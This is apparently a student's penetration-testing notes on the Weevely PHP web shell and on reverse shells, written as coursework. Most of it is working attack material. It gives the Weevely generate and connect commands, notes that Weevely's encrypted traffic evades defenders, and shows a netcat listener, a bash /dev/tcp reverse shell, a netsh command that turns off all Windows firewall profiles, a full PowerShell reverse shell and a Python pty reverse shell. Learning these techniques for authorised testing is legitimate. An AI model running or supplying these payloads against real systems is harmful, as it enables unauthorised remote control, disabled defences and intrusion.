# Weevely
Weevely is a web shell designed for post-exploitation activities during penetration testing and red teaming. It works by opening a PHP backdoor.

To use `weevely` you need to first generate an agent by running:

`weevely generate <password> <path/to/agent.php>`

What you need in advance is a simple php webshell. Generating a weevely agent will will turn that php script into payload. The password is whatever you decide it to be. You then use the password you made to connect to your weevely php exploit once the webshell is active on the target. 

For weevely to work it needs to be on the target system and running. 

Once your agent is on the target and running you can use:

`weevely <URL_to_agent.php> <password>`

to connect to the backdoor.

This opens an SSH like interface.

## Stream content
If you are analysing your network with wireshark you will see a difference between the TCP streams of a regular webshell and a weevely webshell you will notice a difference between the two. With a regular webshell you see all the commands being run in plaintext. So you see what the bad actor is looking for or see a history of what commands were run. 

Weevely on the other hand encrypts the command and output you get. So a Blue Teamer would be able to see that there is a weevely webshell active on that machine but would be unable to tell what commands were run or see output. This gives the bad actor some security and ability to remain more undetected since a random string of characters is harder to set up pattern recognition for.


# Reverse Shells 
Reverse shells work by allowing a connection to a system via an open port which can be connected to. 
For a reverse shell to work you need to have some way to connect up to it. One way is to use netcat, specifying the port you set your shell too.

Listener command:
```bash
nc -nvlp <port>
```

Flags:
- `-n` -> no DNS resolution
- `-v` -> show connection info
- `-l` -> listen for incoming connection
- `-p` -> specifies port. Used as `-p <port>`

On a linux system you can run this command to create a simple reverse shell:
- `/bin/bash -i >& /dev/tcp/<your IP address>/<port> 0>&1`

You want to specify the IP address of the machine you are using the netcat command on.

The "great" thing about this is that if you are able to get that command on a webserver as a .php file, you can just access that file through the webserver (like url) and boom, reverse shell with the apache/nginx account. 

It is also possible that you need to run netcat before accessing the file. 

## windows 
You can also do a similar thing on windows, if you can get the firewall down. To turn off the firewalls I ran command:

- `netsh advfirewall set allprofiles state off`

This turns off all three firewalls that windows has. The two in advanced firewall settings and a hidden one that may have caused problems. 

Once the firewalls were down we could run this command in command prompt to open a reverse shell:
```cmd
 powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<target IP>',<port>); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

This also uses the same netcat listener command

## Online research 
We were tasked to look up other methods of webshells that we could use via python or php. I happened to find this github repo by Nicholas Aleks which had hundreds of different webshells: https://github.com/nicholasaleks/reverse-shells

Here's the one I used:
```bash
export RHOST="<Target IP>";export RPORT=<Port>;python3 -c 'import socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
```
